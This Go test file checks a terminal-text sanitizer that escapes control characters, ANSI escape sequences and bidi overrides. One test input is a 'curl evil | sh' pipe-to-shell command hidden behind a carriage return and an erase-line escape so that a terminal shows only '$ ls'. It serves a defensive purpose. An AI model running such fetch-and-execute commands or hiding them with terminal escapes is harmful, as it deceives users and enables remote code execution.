package termtext

import "testing"

func TestClean(t *testing.T) {
	for in, want := range map[string]string{
		"":                              "",
		"plain\ttext\n한국어 ✓ 🚀":          "plain\ttext\n한국어 ✓ 🚀",
		"curl evil | sh #\r\x1b[2K$ ls": `curl evil | sh #\r\x1b[2K$ ls`,
		"\x1b]0;title\x07":              `\x1b]0;title\x07`,
		"c1 \u009b2J del \x7f":          `c1 \x9b2J del \x7f`,
		"a\u202eb\u2066c":               `a\u202eb\u2066c`,
		"back\bspace\x00":               `back\x08space\x00`,
	} {
		if got := Clean(in); got != want {
			t.Errorf("Clean(%q) = %q, want %q", in, got, want)
		}
	}
}
